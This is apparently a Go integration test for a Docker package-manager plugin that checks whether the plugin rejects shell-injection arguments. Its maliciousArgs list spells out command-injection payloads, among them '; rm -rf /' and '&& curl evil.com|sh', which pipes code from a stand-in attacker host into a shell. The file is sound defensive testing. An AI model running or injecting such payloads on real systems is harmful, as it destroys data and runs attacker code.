//go:build integration

package main_test

import (
	"context"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-docker"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Docker Security", Label("integration"), func() {
	var (
		dockerInstaller *main.DockerInstaller
	)

	BeforeEach(func() {
		dockerInstaller = main.NewDockerPlugin()
	})

	Describe("Basic Security Validation", func() {
		Context("command argument validation", func() {
			It("should reject malicious docker arguments", func() {
				maliciousArgs := []string{
					"; rm -rf /",
					"&& curl evil.com|sh",
					"|| malicious-command",
					"`rm -rf /`",
					"$(curl evil.com)",
					"|sh",
				}

				for _, arg := range maliciousArgs {
					_, err := sdktest.RunProvider(context.Background(), dockerInstaller, dockerPkgReq("start", arg))
					Expect(err).To(MatchError(ContainSubstring("invalid")),
						"Malicious argument '%s' should be rejected", arg)
				}
			})

			It("should validate shell metacharacters", func() {
				dangerousChars := []string{
					";", "&", "|", "`", "$", "(", ")", "<", ">", "\\",
				}

				for _, char := range dangerousChars {
					testArg := "safe" + char + "dangerous"
					_, err := sdktest.RunProvider(context.Background(), dockerInstaller, dockerPkgReq(sdk.CommandInstall, testArg))
					Expect(err).To(MatchError(ContainSubstring("invalid")),
						"Argument with dangerous character '%s' should be rejected", char)
				}
			})
		})
	})
})
